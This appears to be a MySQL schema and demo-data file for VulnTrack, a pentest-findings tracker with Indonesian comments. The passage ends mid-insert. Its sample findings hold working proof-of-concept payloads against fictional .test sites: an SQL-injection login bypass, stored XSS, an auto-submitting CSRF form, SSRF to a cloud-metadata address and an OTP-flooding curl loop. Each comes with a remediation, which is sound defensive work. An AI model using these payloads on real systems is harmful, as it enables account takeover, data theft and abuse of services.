-- ============================================================================
--  VulnTrack - Web Application Vulnerability Management Platform
--  Skema database MySQL / MariaDB + data contoh (demo)
-- ----------------------------------------------------------------------------
--  Cara import:
--  1. Buka http://localhost/phpmyadmin di XAMPP
--  2. Pilih tab "SQL", tempel isi file ini, lalu klik "Kirim" (Go)
--     atau gunakan tab "Import" dan pilih file vulntrack.sql
--  3. Login default: admin / Admin123!  (segera ganti di Profile Settings)
--
--  Data contoh bersifat fiktif dan dapat dihapus setelah mencoba aplikasi.
--  Bagian data contoh diawali komentar "DATA CONTOH".
-- ============================================================================

CREATE DATABASE IF NOT EXISTS vulntrack
  CHARACTER SET utf8mb4
  COLLATE utf8mb4_unicode_ci;

USE vulntrack;

SET FOREIGN_KEY_CHECKS = 0;
DROP TABLE IF EXISTS activities;
DROP TABLE IF EXISTS reports;
DROP TABLE IF EXISTS vulnerabilities;
DROP TABLE IF EXISTS targets;
DROP TABLE IF EXISTS owasp_categories;
DROP TABLE IF EXISTS login_attempts;
DROP TABLE IF EXISTS users;
SET FOREIGN_KEY_CHECKS = 1;

-- ----------------------------------------------------------------------------
-- Tabel pengguna (admin / pentester yang menggunakan VulnTrack)
-- ----------------------------------------------------------------------------
CREATE TABLE users (
  id            INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
  name          VARCHAR(100) NOT NULL,
  username      VARCHAR(50)  NOT NULL,
  email         VARCHAR(120) NOT NULL,
  password      VARCHAR(255) NOT NULL,                     -- hash bcrypt, bukan teks biasa
  avatar_color  VARCHAR(7)   NOT NULL DEFAULT '#6366f1',
  last_login_at DATETIME     NULL,
  created_at    TIMESTAMP    NOT NULL DEFAULT CURRENT_TIMESTAMP,
  updated_at    TIMESTAMP    NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
  UNIQUE KEY uq_users_username (username),
  UNIQUE KEY uq_users_email (email)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;

-- ----------------------------------------------------------------------------
-- Tabel catatan percobaan login (pembatas brute-force)
-- ----------------------------------------------------------------------------
CREATE TABLE login_attempts (
  id          INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
  identifier  VARCHAR(120) NOT NULL,                       -- username/email yang dicoba
  ip_address  VARCHAR(45)  NOT NULL,
  success     TINYINT(1)   NOT NULL DEFAULT 0,
  created_at  TIMESTAMP    NOT NULL DEFAULT CURRENT_TIMESTAMP,
  KEY idx_login_identifier (identifier, created_at),
  KEY idx_login_ip (ip_address, created_at)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;

-- ----------------------------------------------------------------------------
-- Tabel kategori OWASP Top 10 2021
-- ----------------------------------------------------------------------------
CREATE TABLE owasp_categories (
  id          INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
  code        VARCHAR(10)  NOT NULL,                       -- contoh: A03:2021
  name        VARCHAR(150) NOT NULL,
  description TEXT         NULL,
  UNIQUE KEY uq_owasp_code (code)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;

-- ----------------------------------------------------------------------------
-- Tabel target pengujian (aplikasi web / API yang diuji)
-- ----------------------------------------------------------------------------
CREATE TABLE targets (
  id          INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
  user_id     INT UNSIGNED NOT NULL,                       -- pengguna yang menambahkan target
  name        VARCHAR(120) NOT NULL,
  url         VARCHAR(255) NOT NULL,
  environment ENUM('production','staging','development') NOT NULL DEFAULT 'production',
  status      ENUM('active','archived') NOT NULL DEFAULT 'active',
  description TEXT         NULL,
  created_at  TIMESTAMP    NOT NULL DEFAULT CURRENT_TIMESTAMP,
  updated_at  TIMESTAMP    NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
  KEY idx_targets_user (user_id),
  CONSTRAINT fk_targets_user FOREIGN KEY (user_id) REFERENCES users (id) ON DELETE CASCADE
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;

-- ----------------------------------------------------------------------------
-- Tabel kerentanan (temuan pengujian)
-- ----------------------------------------------------------------------------
CREATE TABLE vulnerabilities (
  id                INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
  target_id         INT UNSIGNED NOT NULL,
  owasp_category_id INT UNSIGNED NOT NULL,
  user_id           INT UNSIGNED NOT NULL,                 -- pentester yang menemukan
  title             VARCHAR(160) NOT NULL,
  severity          ENUM('critical','high','medium','low','info') NOT NULL,  -- diturunkan dari skor CVSS
  cvss_score        DECIMAL(3,1) NOT NULL,                 -- 0.0 - 10.0
  cvss_vector       VARCHAR(80)  NOT NULL,                 -- contoh: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
  endpoint          VARCHAR(255) NOT NULL,
  http_method       ENUM('GET','POST','PUT','PATCH','DELETE','HEAD','OPTIONS') NOT NULL DEFAULT 'GET',
  description       TEXT NOT NULL,
  evidence          TEXT NULL,                             -- bukti pengujian / proof of concept
  impact            TEXT NULL,
  recommendation    TEXT NULL,
  status            ENUM('open','in_progress','fixed','accepted_risk','false_positive') NOT NULL DEFAULT 'open',
  discovered_at     DATE NOT NULL,
  fixed_at          DATE NULL,
  created_at        TIMESTAMP NOT NULL DEFAULT CURRENT_TIMESTAMP,
  updated_at        TIMESTAMP NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
  KEY idx_vulns_target (target_id),
  KEY idx_vulns_owasp (owasp_category_id),
  KEY idx_vulns_severity (severity),
  KEY idx_vulns_status (status),
  KEY idx_vulns_discovered (discovered_at),
  CONSTRAINT fk_vulns_target FOREIGN KEY (target_id) REFERENCES targets (id) ON DELETE CASCADE,
  CONSTRAINT fk_vulns_owasp   FOREIGN KEY (owasp_category_id) REFERENCES owasp_categories (id),
  CONSTRAINT fk_vulns_user    FOREIGN KEY (user_id) REFERENCES users (id)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;

-- ----------------------------------------------------------------------------
-- Tabel laporan pengujian keamanan
-- ----------------------------------------------------------------------------
CREATE TABLE reports (
  id           INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
  report_no    VARCHAR(20)  NOT NULL,                      -- contoh: VTR-2026-0001
  target_id    INT UNSIGNED NOT NULL,
  user_id      INT UNSIGNED NOT NULL,                      -- penyusun laporan
  title        VARCHAR(160) NOT NULL,
  report_type  ENUM('penetration_test','vulnerability_assessment','retest') NOT NULL DEFAULT 'penetration_test',
  period_start DATE NULL,
  period_end   DATE NULL,
  summary      TEXT NOT NULL,                              -- ringkasan eksekutif
  methodology  TEXT NULL,
  created_at   TIMESTAMP NOT NULL DEFAULT CURRENT_TIMESTAMP,
  updated_at   TIMESTAMP NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
  UNIQUE KEY uq_reports_no (report_no),
  KEY idx_reports_target (target_id),
  CONSTRAINT fk_reports_target FOREIGN KEY (target_id) REFERENCES targets (id) ON DELETE CASCADE,
  CONSTRAINT fk_reports_user   FOREIGN KEY (user_id) REFERENCES users (id)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;

-- ----------------------------------------------------------------------------
-- Tabel log aktivitas (ditampilkan sebagai "Aktivitas Terbaru" di dashboard)
-- ----------------------------------------------------------------------------
CREATE TABLE activities (
  id          BIGINT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
  user_id     INT UNSIGNED NULL,
  action      VARCHAR(40)  NOT NULL,                       -- login, create, update, delete, status, export
  entity_type VARCHAR(40)  NOT NULL,                       -- target, vulnerability, report, user
  entity_id   INT UNSIGNED NULL,
  description VARCHAR(255) NOT NULL,
  created_at  TIMESTAMP    NOT NULL DEFAULT CURRENT_TIMESTAMP,
  KEY idx_activities_created (created_at),
  CONSTRAINT fk_activities_user FOREIGN KEY (user_id) REFERENCES users (id) ON DELETE SET NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_unicode_ci;


-- ============================================================================
--  DATA CONTOH (dapat dihapus jika ingin memulai dari data kosong)
-- ============================================================================

-- Akun administrator. Kata sandi: Admin123! (disimpan sebagai hash bcrypt cost 12).
INSERT INTO users (name, username, email, password, avatar_color) VALUES
('Administrator', 'admin', 'admin@vulntrack.test', '$2y$12$yQelMaB8FzCA2y6BoGI/6uQmbkPgT3DFnZPA4ZRNpeZpIgZ1nMmQS', '#6366f1');

-- OWASP Top 10 2021
INSERT INTO owasp_categories (code, name, description) VALUES
('A01:2021', 'Broken Access Control', 'Pembatasan akses tidak ditegakkan dengan benar sehingga pengguna dapat mengakses data atau fungsi di luar haknya, misalnya IDOR, eskalasi hak akses, atau akses langsung ke halaman administratif.'),
('A02:2021', 'Cryptographic Failures', 'Kegagalan terkait kriptografi yang menyebabkan data sensitif terpapar, misalnya enkripsi lemah, transmisi tanpa TLS, algoritma usang, atau penyimpanan kata sandi tanpa hashing.'),
('A03:2021', 'Injection', 'Data tidak tepercaya dikirim ke interpreter sebagai bagian dari perintah atau kueri, misalnya SQL injection, command injection, NoSQL injection, LDAP injection, dan Cross-Site Scripting (XSS).'),
('A04:2021', 'Insecure Design', 'Kekurangan pada tahap desain: tidak ada threat modeling, pola desain yang tidak aman, atau kontrol keamanan yang tidak direncanakan sejak awal sehingga menimbulkan kelemahan logika bisnis.'),
('A05:2021', 'Security Misconfiguration', 'Konfigurasi default yang tidak aman, fitur berlebih yang aktif, mode debug yang menyala, pesan error yang terlalu detail, header keamanan yang hilang, atau directory listing.'),
('A06:2021', 'Vulnerable and Outdated Components', 'Penggunaan pustaka, framework, runtime, atau modul pihak ketiga yang memiliki CVE yang diketahui atau sudah tidak didukung lagi (end-of-life).'),
('A07:2021', 'Identification and Authentication Failures', 'Kelemahan pada konfirmasi identitas pengguna, misalnya kredensial default atau lemah, tidak adanya MFA, sesi yang tidak dikelola dengan baik, user enumeration, atau tidak adanya pembatasan percobaan login.'),
('A08:2021', 'Software and Data Integrity Failures', 'Kode dan infrastruktur tidak dilindungi dari perubahan yang tidak sah, misalnya insecure deserialization, pembaruan tanpa verifikasi tanda tangan, atau dependensi dari sumber yang tidak tepercaya.'),
('A09:2021', 'Security Logging and Monitoring Failures', 'Waktu deteksi dan respons insiden menjadi lambat karena pencatatan (logging), monitoring, dan peringatan (alerting) yang tidak memadai.'),
('A10:2021', 'Server-Side Request Forgery (SSRF)', 'Aplikasi mengambil sumber daya jarak jauh berdasarkan URL dari pengguna tanpa memvalidasi tujuannya, sehingga dapat dipakai menjangkau layanan internal.');;

-- Target pengujian
INSERT INTO targets (user_id, name, url, environment, status, description, created_at) VALUES
(1, 'Portal Karyawan HRIS', 'https://hris.praksacompany.test', 'production', 'active', 'Aplikasi manajemen SDM: data karyawan, pengajuan cuti, payroll, dan penilaian kinerja. Lingkungan production diakses oleh sekitar 850 karyawan.', DATE_SUB(NOW(), INTERVAL 170 DAY)),
(1, 'E-Commerce Bazarin', 'https://bazarin.test', 'production', 'active', 'Platform belanja daring: katalog produk, keranjang, pembayaran, ulasan pelanggan, dan akun pengguna.', DATE_SUB(NOW(), INTERVAL 150 DAY)),
(1, 'API Mobile Banking Simpeda', 'https://api.simpeda.test/v2', 'production', 'active', 'REST API yang melayani aplikasi mobile banking: cek saldo, transfer, mutasi rekening, dan permintaan OTP.', DATE_SUB(NOW(), INTERVAL 130 DAY)),
(1, 'Sistem Informasi Akademik (SIAKAD)', 'https://siakad.univnusantara.test', 'staging', 'active', 'Portal akademik mahasiswa: pengisian KRS, kartu ujian, nilai, jadwal kuliah, dan pembayaran UKT. Diuji pada lingkungan staging.', DATE_SUB(NOW(), INTERVAL 110 DAY)),
(1, 'Dashboard Analitik Internal', 'https://analytics.internal.test', 'development', 'active', 'Dashboard internal tim data: laporan penjualan, funnel konversi, dan KPI operasional. Lingkungan development.', DATE_SUB(NOW(), INTERVAL 90 DAY)),
(1, 'Portal Vendor Pengadaan', 'https://vendor.pengadaan.test', 'production', 'archived', 'Portal pendaftaran vendor, unduhan dokumen lelang, dan unggah penawaran. Pengujian tahun lalu; aplikasi sudah diganti versi baru sehingga target diarsipkan.', DATE_SUB(NOW(), INTERVAL 70 DAY));;

-- Kerentanan (severity dan cvss_score dihitung otomatis dari cvss_vector)
INSERT INTO vulnerabilities (target_id, owasp_category_id, user_id, title, severity, cvss_score, cvss_vector,
  endpoint, http_method, description, evidence, impact, recommendation, status, discovered_at, fixed_at, created_at) VALUES
(1, 3, 1, 'SQL Injection pada Endpoint Login', 'critical', 9.8, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
  '/api/auth/login', 'POST', 'Nilai field email pada body JSON di endpoint /api/auth/login digabungkan langsung ke dalam kueri SQL tanpa parameterisasi. Karakter kutip pada input memecah struktur kueri sehingga kondisi autentikasi dapat dilewati dan kueri dapat diubah untuk membaca tabel lain.',
  'POST /api/auth/login HTTP/1.1
Host: hris.praksacompany.test
Content-Type: application/json

{"email":"admin@praksacompany.test'' -- -","password":"salah"}

HTTP/1.1 200 OK
{"token":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOjF9...","user":{"id":1,"role":"admin"}}

-- Kueri yang terbentuk:
SELECT * FROM users WHERE email = ''admin@praksacompany.test'' -- -'' AND password = ''...''',
  'Penyerang dapat masuk sebagai administrator tanpa mengetahui kata sandi, membaca data pribadi seluruh karyawan (NIK, nomor telepon, data gaji), serta berpotensi mengubah atau menghapus data melalui kueri lanjutan.',
  'Gunakan prepared statement (parameterized query) pada seluruh kueri, termasuk klausa ORDER BY.
Terapkan validasi format email dan batasi panjang input pada sisi server.
Gunakan akun database dengan privilege minimum (hanya SELECT/INSERT/UPDATE yang diperlukan).
Aktifkan logging dan alerting untuk kegagalan kueri berulang.',
  'open', DATE_SUB(CURDATE(), INTERVAL 3 DAY), NULL, DATE_SUB(NOW(), INTERVAL 3 DAY)),

(1, 1, 1, 'Insecure Direct Object Reference (IDOR) pada Detail Karyawan', 'medium', 6.5, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N',
  '/api/employees/{id}', 'GET', 'Endpoint /api/employees/{id} menerima nomor ID karyawan dan mengembalikan profil lengkap tanpa memeriksa apakah pengguna yang meminta berhak atas data tersebut. Dengan mengganti nilai id secara berurutan, akun karyawan biasa dapat membaca profil karyawan lain.',
  'GET /api/employees/1042 HTTP/1.1
Host: hris.praksacompany.test
Authorization: Bearer <token karyawan biasa>

HTTP/1.1 200 OK
{"id":1042,"name":"Dewi Lestari","nik":"3174051508920004","salary":12500000,"phone":"0812xxxxxx"}',
  'Terungkapnya data pribadi karyawan lain seperti NIK, nomor telepon, alamat, dan informasi gaji. Kebocoran ini berpotensi melanggar ketentuan pelindungan data pribadi dan merusak kepercayaan karyawan.',
  'Terapkan pemeriksaan otorisasi per objek di sisi server (bandingkan id pada data dengan hak akses pengguna).
Gunakan identifier acak (UUID) alih-alih nomor urut.
Kembalikan respons 404 untuk objek yang tidak berhak diakses agar tidak membocorkan keberadaan data.',
  'in_progress', DATE_SUB(CURDATE(), INTERVAL 12 DAY), NULL, DATE_SUB(NOW(), INTERVAL 12 DAY)),

(1, 7, 1, 'Kredensial Default pada Panel Administrasi (admin / admin123)', 'critical', 9.8, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H',
  '/admin/login', 'POST', 'Panel administrasi pada /admin masih menggunakan akun bawaan vendor dengan kredensial admin / admin123. Akun tersebut tidak pernah diubah setelah instalasi dan memiliki hak penuh terhadap seluruh aplikasi.',
  'POST /admin/login HTTP/1.1
Host: hris.praksacompany.test
Content-Type: application/x-www-form-urlencoded

username=admin&password=admin123

HTTP/1.1 302 Found
Location: /admin/dashboard
Set-Cookie: admin_session=...',
  'Penyerang dapat mengambil alih panel administrasi dan mengubah data seluruh karyawan, membuat akun baru, atau menonaktifkan fitur keamanan.',
  'Hapus atau nonaktifkan seluruh akun bawaan setelah instalasi.
Terapkan kebijakan kata sandi kuat dan wajibkan MFA untuk akun administratif.
Batasi akses panel administrasi ke jaringan internal atau melalui VPN.
Periksa log untuk aktivitas mencurigakan pada akun tersebut.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 40 DAY), DATE_SUB(CURDATE(), INTERVAL 30 DAY), DATE_SUB(NOW(), INTERVAL 40 DAY)),

(1, 5, 1, 'Header Keamanan HTTP Belum Diterapkan (HSTS, CSP, X-Frame-Options)', 'info', 0.0, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N',
  '/', 'GET', 'Respons HTTP aplikasi tidak menyertakan header Strict-Transport-Security (HSTS), Content-Security-Policy (CSP), X-Frame-Options, dan X-Content-Type-Options. Tanpa header tersebut, perlindungan terhadap clickjacking, serangan downgrade protokol, dan injeksi skrip menjadi bergantung sepenuhnya pada pengaturan browser pengguna.',
  'HTTP/1.1 200 OK
Date: Mon, 07 Dec 2026 03:21:10 GMT
Server: nginx
Content-Type: text/html; charset=utf-8

-- Header keamanan yang diharapkan tidak ditemukan:
Strict-Transport-Security: (tidak ada)
Content-Security-Policy: (tidak ada)
X-Frame-Options: (tidak ada)
X-Content-Type-Options: (tidak ada)',
  'Tidak ada dampak langsung pada kerahasiaan, integritas, atau ketersediaan data. Namun tidak adanya header keamanan mempermudah serangan pendukung seperti clickjacking dan injeksi konten dari sumber eksternal.',
  'Tambahkan header Strict-Transport-Security dengan max-age minimal 6 bulan setelah memastikan seluruh subdomain mendukung HTTPS.
Terapkan Content-Security-Policy yang membatasi sumber skrip ke domain aplikasi sendiri.
Tambahkan X-Frame-Options: DENY dan X-Content-Type-Options: nosniff.',
  'open', DATE_SUB(CURDATE(), INTERVAL 35 DAY), NULL, DATE_SUB(NOW(), INTERVAL 35 DAY)),

(1, 7, 1, 'Sesi Pengguna Tidak Dihapus Setelah Logout', 'medium', 5.4, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N',
  '/api/auth/logout', 'POST', 'Proses logout hanya menghapus token dari penyimpanan lokal aplikasi tanpa mencabut token pada server. Token yang telah digunakan tetap valid sampai masa berlakunya berakhir sekitar 24 jam kemudian.',
  'POST /api/auth/logout (dengan token T1) -> HTTP/1.1 200 {"message":"logged out"}

GET /api/me
Authorization: Bearer T1

HTTP/1.1 200 OK
{"id":17,"name":"Budi Santoso"}   <- token masih valid setelah logout',
  'Token yang sempat dicuri, misalnya melalui malware atau perangkat bersama, tetap dapat dipakai untuk mengakses akun korban walaupun korban sudah melakukan logout.',
  'Simpan token pada server (tabel sesi atau daftar pencabutan) dan tandai tidak valid saat logout.
Gunakan token berumur pendek dan refresh token yang juga dicabut saat logout.
Terapkan pembatasan jumlah sesi aktif per akun.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 28 DAY), DATE_SUB(CURDATE(), INTERVAL 20 DAY), DATE_SUB(NOW(), INTERVAL 28 DAY)),

(1, 5, 1, 'Pesan Error Mengungkap Stack Trace dan Jalur Aplikasi', 'medium', 4.3, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N',
  '/api/reports/{id}', 'GET', 'Ketika parameter id bukan angka, server mengembalikan pesan error lengkap berisi stack trace, versi framework, jalur absolut di server, dan sebagian kueri SQL yang gagal.',
  'GET /api/reports/abc HTTP/1.1

HTTP/1.1 500 Internal Server Error
{"error":"SQLSTATE[22P02]: Invalid text representation...","trace":["/var/www/hris/vendor/laravel/framework/src/Illuminate/Database/Connection.php(664)","/var/www/hris/app/Models/Report.php(28)"]}',
  'Informasi struktur internal aplikasi membantu penyerang menyusun serangan berikutnya, misalnya mengetahui framework, versi, dan struktur direktori untuk dieksploitasi.',
  'Nonaktifkan output error detail (APP_DEBUG=false) pada lingkungan production.
Tampilkan halaman error generik kepada pengguna dan simpan detail di log server.
Validasi tipe parameter id sebelum memproses kueri.',
  'open', DATE_SUB(CURDATE(), INTERVAL 33 DAY), NULL, DATE_SUB(NOW(), INTERVAL 33 DAY)),

(2, 3, 1, 'Stored Cross-Site Scripting (XSS) pada Ulasan Produk', 'medium', 5.4, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N',
  '/api/products/{id}/reviews', 'POST', 'Kolom ulasan produk menyimpan teks apa adanya tanpa sanitasi. Saat ulasan ditampilkan kepada pengunjung lain, skrip yang disisipkan ikut dijalankan di browser mereka.',
  'POST /api/products/881/reviews
{"rating":5,"comment":"<img src=x onerror=alert(document.domain)>"}

-- Ulasan tersimpan tanpa perubahan:
GET /api/products/881/reviews -> "comment":"<img src=x onerror=alert(document.domain)>"
-- Skrip berjalan ketika ulasan dirender di halaman produk.',
  'Skrip penyerang dapat berjalan di browser setiap pengunjung halaman produk, memungkinkan pencurian cookie atau token sesi, pengalihan ke situs palsu, dan perubahan tampilan halaman (defacement).',
  'Lakukan output encoding sesuai konteks (HTML entity untuk teks, encoding URL untuk atribut) sebelum menampilkan ulasan.
Gunakan pustaka sanitasi yang teruji untuk konten kaya seperti HTML Purifier.
Terapkan Content-Security-Policy sebagai lapisan pertahanan tambahan.',
  'open', DATE_SUB(CURDATE(), INTERVAL 8 DAY), NULL, DATE_SUB(NOW(), INTERVAL 8 DAY)),

(2, 1, 1, 'Cross-Site Request Forgery (CSRF) pada Perubahan Alamat Pengiriman', 'medium', 5.4, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N',
  '/api/account/address', 'POST', 'Endpoint perubahan alamat pengiriman tidak memeriksa token CSRF maupun asal request. Halaman eksternal dapat mengirim request ke endpoint ini memakai cookie sesi korban yang masih login.',
  '<!-- halaman di domain penyerang -->
<form action="https://bazarin.test/api/account/address" method="POST">
  <input name="address" value="Jl. Penyerang No. 1">
</form>
<script>document.forms[0].submit()</script>

-- Alamat korban berubah tanpa interaksi apa pun setelah mengunjungi halaman tersebut.',
  'Penyerang dapat mengalihkan pengiriman pesanan korban ke alamat lain. Korban kehilangan barang yang sudah dibayar dan penyerang memperoleh data pribadi terkait pesanan.',
  'Gunakan token CSRF unik per sesi dan wajibkan pada setiap request yang mengubah data.
Verifikasi header Origin atau Referer pada request sensitif.
Gunakan cookie SameSite=Strict untuk sesi autentikasi.',
  'fixed', DATE_SUB(CURDATE(), INTERVAL 22 DAY), DATE_SUB(CURDATE(), INTERVAL 15 DAY), DATE_SUB(NOW(), INTERVAL 22 DAY)),

(2, 4, 1, 'Keranjang Belanja Menerima Kuantitas Negatif (Business Logic Flaw)', 'medium', 6.5, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N',
  '/api/cart/items', 'POST', 'Validasi kuantitas hanya dilakukan di sisi browser. Server menerima nilai negatif pada field quantity sehingga total belanja berkurang dan dapat menjadi nilai negatif yang menghasilkan saldo piutang pada akun pelanggan.',
  'POST /api/cart/items
{"product_id":881,"quantity":-5}

HTTP/1.1 200 OK
{"items":[{"product_id":881,"quantity":-5,"subtotal":-2495000}],"grand_total":-2495000}',
  'Integritas data transaksi terganggu: penyerang dapat memperoleh saldo atau mengurangi total pembayaran pesanan lainnya. Perusahaan mengalami kerugian finansial langsung.',
  'Validasi nilai kuantitas di sisi server (bilangan bulat positif dengan batas maksimum).
Hitung ulang total harga di server, jangan mempercayai nilai dari klien.
Tambahkan pengujian otomatis untuk skenario nilai batas dan nilai negatif.',
  'open', DATE_SUB(CURDATE(), INTERVAL 18 DAY), NULL, DATE_SUB(NOW(), INTERVAL 18 DAY)),

(2, 10, 1, 'Server-Side Request Forgery (SSRF) pada Impor Gambar dari URL', 'high', 7.1, 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:L/A:N',
  '/api/products/import-image', 'POST', 'Fitur impor gambar produk mengunduh berkas dari URL yang diberikan pengguna tanpa memeriksa tujuannya. Server dapat diarahkan untuk mengakses layanan internal yang tidak terhubung ke internet.',
  'POST /api/products/import-image
{"image_url":"http://169.254.169.254/latest/meta-data/"}

HTTP/1.1 200 OK
{"file":"imported_8f21.png","size":1852,"content_type":"text/plain"}

GET /api/products/import-image/preview?file=imported_8f21.png -> berisi metadata instance internal',
  'Penyerang dapat membaca metadata layanan cloud internal, memindai jaringan internal, dan berpotensi mengakses layanan administratif yang tidak dilindungi dari jaringan server.',
  'Gunakan daftar izin (allowlist) domain untuk URL yang boleh diimpor.
Blokir alamat IP privat, loopback, dan link-local setelah resolusi DNS (termasuk cek redirect).
Keluarkan request melalui proxy keluar yang terisolasi.',
  'open', DATE_SUB(CURDATE(), INTERVAL 6 DAY), NULL, DATE_SUB(NOW(), INTERVAL 6 DAY)),

(2, 6, 1, 'Komponen jQuery 1.12.4 Rentan (CVE-2015-9251, CVE-2019-11358)', 'medium', 4.3, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N',
  '/assets/js/jquery.min.js', 'GET', 'Front-end memuat pustaka jQuery versi 1.12.4 yang memiliki kerentanan yang telah dipublikasikan. Versi tersebut rentan terhadap XSS lintas domain pada respons Ajax dan polusi prototipe yang dapat dimanfaatkan untuk injeksi skrip.',
  'GET /assets/js/jquery.min.js

/*! jQuery v1.12.4 | (c) jQuery Foundation | jquery.org/license */

-- Rujukan:
CVE-2015-9251 - jQuery sebelum 3.0.0 memungkinkan XSS pada respons Ajax lintas domain dengan Content-Type text.
CVE-2019-11358 - jQuery sebelum 3.4.0 memungkinkan polusi prototipe melalui $.extend(true, {}, ...).',
  'Penyerang yang dapat memanipulasi respons Ajax atau data yang diproses pustaka berpotensi menjalankan skrip di konteks aplikasi.',
  'Perbarui jQuery ke versi terbaru yang masih didukung (3.7.x atau lebih baru).
Lakukan pemindaian dependensi (Software Composition Analysis) secara berkala.
Catat komponen pihak ketiga pada daftar inventaris untuk mempermudah pembaruan.',
  'in_progress', DATE_SUB(CURDATE(), INTERVAL 25 DAY), NULL, DATE_SUB(NOW(), INTERVAL 25 DAY)),

(2, 5, 1, 'Direktori Cadangan Dapat Diakses Publik (Directory Listing)', 'high', 7.5, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N',
  '/backup/', 'GET', 'Folder /backup/ berisi arsip basis data dan kode aplikasi lama. Folder tersebut dapat diakses publik dan web server menampilkan daftar isinya karena direktori tidak memiliki halaman indeks.',
  'GET /backup/ HTTP/1.1

HTTP/1.1 200 OK

Index of /backup/
bazarin_db_2026-12-10.sql.gz   14-Dec-2026 02:00   48M
bazarin_app_v2.3.1.zip        02-Nov-2026 10:12  112M',
  'Penyerang dapat mengunduh seluruh cadangan basis data yang memuat data pribadi pelanggan dan hash kata sandi, serta kode aplikasi untuk mempelajari kelemahan lain.',
  'Pindahkan cadangan ke luar folder yang dapat diakses web.
Nonaktifkan directory listing pada konfigurasi web server.
Batasi akses ke path administratif berdasarkan alamat IP dan tambahkan autentikasi.
Periksa log akses untuk memastikan tidak ada unduhan oleh pihak tidak berwenang.',
  'open', DATE_SUB(CURDATE(), INTERVAL 15 DAY), NULL, DATE_SUB(NOW(), INTERVAL 15 DAY)),

(2, 7, 1, 'User Enumeration pada Form Login', 'low', 3.7, 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:L/I:N/A:N',
  '/api/auth/signin', 'POST', 'Form login memberikan pesan yang berbeda untuk email yang tidak terdaftar dan kata sandi yang salah. Perbedaan pesan memungkinkan penyerang mendaftar akun yang terdaftar di sistem.',
  'POST /api/auth/signin {"email":"tidakada@x.test","password":"a"}
-> 404 {"error":"Akun dengan email ini tidak terdaftar"}

POST /api/auth/signin {"email":"demo@bazarin.test","password":"a"}
-> 401 {"error":"Kata sandi salah"}',
  'Penyerang memperoleh daftar akun valid yang dapat dipakai untuk serangan pengisian kredensial atau phishing yang lebih terarah.',
  'Gunakan pesan yang sama untuk kedua kondisi, misalnya "Email atau kata sandi salah".
Terapkan pembatasan laju (rate limiting) pada endpoint login.
Pertimbangkan autentikasi dengan MFA untuk mengurangi dampak.',
  'open', DATE_SUB(CURDATE(), INTERVAL 100 DAY), NULL, DATE_SUB(NOW(), INTERVAL 100 DAY)),

(3, 7, 1, 'Kekurangan Rate Limiting pada Endpoint Permintaan OTP', 'medium', 5.3, 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L',
  '/v2/auth/otp/request', 'POST', 'Endpoint permintaan OTP dapat dipanggil tanpa pembatasan jumlah dalam satuan waktu. Satu nomor tujuan dapat dikirim ribuan SMS dalam waktu singkat dan kode OTP juga dapat dicoba berulang tanpa penundaan.',
  'for i in $(seq 1 120); do
  curl -s -X POST https://api.simpeda.test/v2/auth/otp/request -d ''{"phone":"0812xxxxxx"}'' &
done

-- 120 respons HTTP 202 Accepted dalam 9 detik; biaya SMS ditanggung bank.',
  'Bank menanggung biaya SMS yang besar, pelanggan terganggu oleh spam, dan layanan SMS gateway berpotensi kehabisan kuota sehingga pelanggan lain tidak dapat menerima OTP.',
  'Terapkan pembatasan laju per nomor telepon, per akun, dan per alamat IP (misalnya maksimal 3 permintaan per 10 menit).
Gunakan CAPTCHA pada permintaan berulang.
Batasi percobaan verifikasi OTP (misalnya 5 kali) dan tampilkan jeda waktu yang makin panjang.',
  'open', DATE_SUB(CURDATE(), INTERVAL 5 DAY), NULL, DATE_SUB(NOW(), INTERVAL 5 DAY)),

